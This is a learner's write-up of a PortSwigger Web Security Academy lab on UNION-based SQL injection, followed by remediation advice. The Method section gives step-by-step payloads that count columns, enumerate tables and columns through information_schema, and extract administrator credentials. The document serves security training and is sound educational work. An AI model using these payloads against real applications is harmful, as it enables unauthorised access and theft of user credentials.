# Lab 08 - SQL Injection: Listing Database Contents (Non-Oracle)

**Platform:** PortSwigger Web Security Academy
**Vulnerability:** SQL Injection - UNION-based
**Goal:** Log in as administrator by extracting credentials from hidden table

## Vulnerability
Parameter: GET /filter?category=
Same UNION injection point as Lab 07, but table/column names were randomised.

## Method
1. Confirmed 2 columns:
   Gifts'+UNION+SELECT+NULL,NULL--+

2. Listed tables via information_schema:
   Gifts'+UNION+SELECT+table_name,NULL+FROM+information_schema.tables--+
   Filtered to public schema to remove system tables:
   ...+WHERE+table_schema='public'--+
   Found: users_<random>

3. Listed columns for that table:
   Gifts'+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_<random>'--+
   Found: username_<random>, password_<random>, email

4. Extracted users:
   Gifts'+UNION+SELECT+username_<random>,password_<random>+FROM+users_<random>--+
   Retrieved administrator credentials from response.

5. Logged in via /login as administrator. Lab marked Solved.

## What I Learned
- When you don't know table names, ask the database about itself via information_schema.
- Randomised names stop guessing - enumeration is required.
- UNION requires same column count and compatible types.

## Impact
Full account takeover - attacker can log in as administrator without knowing password.

## Fix
1. Parameterized queries / prepared statements
2. Do not verify passwords in SQL - fetch user, compare hash in app code
3. Least privilege - web user should not have access to users table if not needed
4. Generic errors, no schema / version leakage
5. Allow-list validation for category values
